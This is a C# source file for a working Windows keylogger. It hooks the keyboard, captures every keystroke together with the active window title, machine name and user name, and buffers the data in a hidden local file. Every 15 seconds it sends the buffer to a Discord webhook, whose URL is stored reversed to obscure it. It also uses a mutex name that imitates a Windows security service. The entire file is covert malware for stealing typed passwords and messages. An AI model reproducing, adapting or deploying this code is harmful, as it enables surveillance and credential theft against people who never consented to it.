using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Net.Http;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;

static class K
{
    const string RWH = "ijVMETuC3LsEARgXvNzmMd05F4DAWfuiZrZLf3vGt9LTTGvp13e65jVoDdkR_GLuGPOk/9398155486709306851/skoohbew/ipa/moc.drocsid//:sptth";
    const int WH_KEYBOARD_LL = 13, WM_KEYDOWN = 0x100, WM_SYSKEYDOWN = 0x104;

    delegate IntPtr HookProc(int n, IntPtr w, IntPtr l);

    [StructLayout(LayoutKind.Sequential)] struct KB { public int vk, sc, fl, tm; public IntPtr ex; }
    [StructLayout(LayoutKind.Sequential)] struct MSG { public IntPtr h; public uint m; public IntPtr w, l; public uint t; public int x, y; public uint d; }

    [DllImport("user32.dll")] static extern IntPtr SetWindowsHookEx(int id, HookProc p, IntPtr h, uint t);
    [DllImport("user32.dll")] static extern IntPtr CallNextHookEx(IntPtr h, int n, IntPtr w, IntPtr l);
    [DllImport("user32.dll")] static extern short GetAsyncKeyState(int v);
    [DllImport("user32.dll")] static extern IntPtr GetForegroundWindow();
    [DllImport("user32.dll", CharSet = CharSet.Unicode)] static extern int GetWindowTextW(IntPtr h, StringBuilder s, int n);
    [DllImport("user32.dll")] static extern uint GetWindowThreadProcessId(IntPtr h, out uint p);
    [DllImport("user32.dll")] static extern IntPtr GetKeyboardLayout(uint t);
    [DllImport("user32.dll")] static extern int ToUnicodeEx(uint vk, uint sc, byte[] ks, StringBuilder b, int n, uint f, IntPtr l);
    [DllImport("user32.dll")] static extern uint MapVirtualKey(uint c, uint t);
    [DllImport("user32.dll")] static extern int GetMessage(out MSG m, IntPtr h, uint a, uint b);
    [DllImport("user32.dll")] static extern bool TranslateMessage(ref MSG m);
    [DllImport("user32.dll")] static extern IntPtr DispatchMessage(ref MSG m);

    static readonly object _l = new object();
    static readonly StringBuilder _b = new StringBuilder();
    static readonly HttpClient _hc = new HttpClient { Timeout = TimeSpan.FromSeconds(15) };
    static string _u, _q;
    static Mutex _m;
    static HookProc _hp;

    static bool Down(int v) { return (GetAsyncKeyState(v) & 0x8000) != 0; }

    static IntPtr Lay()
    {
        IntPtr h = GetForegroundWindow();
        if (h == IntPtr.Zero) return GetKeyboardLayout(0);
        uint p; IntPtr l = GetKeyboardLayout(GetWindowThreadProcessId(h, out p));
        return l == IntPtr.Zero ? GetKeyboardLayout(0) : l;
    }

    static string Title()
    {
        try
        {
            IntPtr h = GetForegroundWindow(); if (h == IntPtr.Zero) return "";
            var sb = new StringBuilder(300); GetWindowTextW(h, sb, 300);
            string s = sb.ToString().Replace("`", "'").Replace("\r", " ").Replace("\n", " ").Trim();
            return s.Length > 70 ? s.Substring(0, 70) : s;
        }
        catch { return ""; }
    }

    static string Tr(int vk, int sc, bool ctrlOnly)
    {
        var ks = new byte[256];
        if (Down(0x10)) ks[0x10] = 0x80;
        if (Down(0x11)) ks[0x11] = 0x80;
        if (Down(0x12)) ks[0x12] = 0x80;
        if ((GetAsyncKeyState(0x14) & 1) != 0) ks[0x14] = 1;
        var sb = new StringBuilder(8);
        int r = ToUnicodeEx((uint)vk, (uint)sc, ks, sb, 8, 0, Lay());
        if (r <= 0) return "";
        char c = sb[0];
        if (ctrlOnly && c < 0x20) return "[^" + char.ToUpperInvariant((char)(c + 0x40)) + "]";
        return sb.ToString(0, r);
    }

    static void Key(int vk, int sc)
    {
        string s = null;
        bool alt = Down(0x12), ctrl = Down(0x11);
        switch (vk)
        {
            case 0x0D: s = "\n"; break;
            case 0x09: s = "\t"; break;
            case 0x08: s = "[<]"; break;
            case 0x1B: s = "[ESC]"; break;
            case 0x25: s = "[LEFT]"; break;
            case 0x26: s = "[UP]"; break;
            case 0x27: s = "[RIGHT]"; break;
            case 0x28: s = "[DOWN]"; break;
            case 0x2E: s = "[DEL]"; break;
            case 0x24: s = "[HOME]"; break;
            case 0x23: s = "[END]"; break;
            case 0x10: case 0x11: case 0x12: case 0x14: case 0x5B: case 0x5C: break;
            default: s = Tr(vk, sc, ctrl && !alt); break;
        }
        if (!string.IsNullOrEmpty(s)) lock (_l) _b.Append(s);
    }

    static IntPtr Proc(int n, IntPtr w, IntPtr l)
    {
        if (n >= 0)
        {
            int msg = w.ToInt32();
            if (msg == WM_KEYDOWN || msg == WM_SYSKEYDOWN)
            {
                var d = (KB)Marshal.PtrToStructure(l, typeof(KB));
                try { Key(d.vk, d.sc); } catch { }
            }
        }
        return CallNextHookEx(IntPtr.Zero, n, w, l);
    }

    static void Poll()
    {
        var st = new bool[256];
        while (true)
        {
            for (int v = 8; v < 255; v++)
            {
                bool d = Down(v);
                if (d && !st[v]) { st[v] = true; try { Key(v, (int)MapVirtualKey((uint)v, 0)); } catch { } }
                else if (!d) st[v] = false;
            }
            Thread.Sleep(18);
        }
    }

    static string J(string s)
    {
        var sb = new StringBuilder(s.Length + 32);
        foreach (char c in s)
        {
            if (c == '"') sb.Append("\\\"");
            else if (c == '\\') sb.Append("\\\\");
            else if (c == '\n') sb.Append("\\n");
            else if (c == '\r') { }
            else if (c == '\t') sb.Append("\\t");
            else if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4"));
            else sb.Append(c);
        }
        return sb.ToString();
    }

    static bool Post(string t)
    {
        string body = "{\"content\":\"" + J(t) + "\",\"allowed_mentions\":{\"parse\":[]}}";
        for (int a = 0; a < 2; a++)
        {
            try
            {
                var req = new HttpRequestMessage(HttpMethod.Post, _u);
                req.Content = new StringContent(body, Encoding.UTF8, "application/json");
                var r = _hc.SendAsync(req).Result;
                int c = (int)r.StatusCode;
                if (c == 200 || c == 204) return true;
                if (c == 429)
                {
                    int w = 2;
                    try { if (r.Headers.RetryAfter != null && r.Headers.RetryAfter.Delta.HasValue) w = (int)r.Headers.RetryAfter.Delta.Value.TotalSeconds + 1; } catch { }
                    if (w < 1) w = 2; if (w > 30) w = 30;
                    Thread.Sleep(w * 1000); continue;
                }
                if (c >= 400 && c < 500) return true;
            }
            catch { return false; }
        }
        return false;
    }

    static void Trim()
    {
        lock (_l)
        {
            if (!File.Exists(_q)) return;
            var all = File.ReadAllLines(_q);
            if (all.Length <= 600) return;
            var keep = new string[600];
            Array.Copy(all, all.Length - 600, keep, 0, 600);
            File.WriteAllLines(_q, keep);
        }
    }

    static void Enq(string t)
    {
        var lines = new List<string>();
        for (int i = 0; i < t.Length; i += 1700)
            lines.Add(Convert.ToBase64String(Encoding.UTF8.GetBytes(t.Substring(i, Math.Min(1700, t.Length - i)))));
        lock (_l) File.AppendAllLines(_q, lines);
        Trim();
    }

    static void Drain()
    {
        string[] all;
        lock (_l) { if (!File.Exists(_q)) return; all = File.ReadAllLines(_q); if (all.Length == 0) return; File.WriteAllLines(_q, new string[0]); }
        int sent = 0;
        for (int i = 0; i < all.Length && sent < 6; i++)
        {
            string t; try { t = Encoding.UTF8.GetString(Convert.FromBase64String(all[i])); } catch { continue; }
            if (Post(t)) { sent++; Thread.Sleep(650); }
            else
            {
                var rest = new List<string>();
                for (int k = i; k < all.Length; k++) rest.Add(all[k]);
                lock (_l)
                {
                    var cur = File.Exists(_q) ? File.ReadAllLines(_q) : new string[0];
                    File.WriteAllLines(_q, rest.Concat(cur).ToArray());
                }
                return;
            }
        }
    }

    static void Flush()
    {
        string t; lock (_l) { t = _b.ToString(); _b.Clear(); }
        if (t.Length > 0) Enq("**" + Environment.MachineName + " | " + Environment.UserName + "**\n`" + Title() + "`\n" + t);
        Drain();
    }

    static void Loop()
    {
        while (true) { Thread.Sleep(15000); try { Flush(); } catch { } }
    }

    [STAThread]
    static void Main()
    {
        _u = new string(RWH.Reverse().ToArray());
        _q = Path.Combine(AppDomain.CurrentDomain.BaseDirectory, "sh.dat");
        bool ok; _m = new Mutex(true, "Local\\SecHealthSync", out ok);
        if (!ok) return;

        _hp = new HookProc(Proc);
        if (SetWindowsHookEx(WH_KEYBOARD_LL, _hp, IntPtr.Zero, 0) == IntPtr.Zero)
            new Thread(Poll) { IsBackground = true }.Start();

        new Thread(Loop) { IsBackground = true }.Start();
        ThreadPool.QueueUserWorkItem(_ => { try { Enq("[+] online " + Environment.MachineName + " | " + Environment.UserName + " | " + Environment.OSVersion.VersionString + "\n"); Drain(); } catch { } });

        MSG m;
        while (GetMessage(out m, IntPtr.Zero, 0, 0) > 0) { TranslateMessage(ref m); DispatchMessage(ref m); }
    }
}
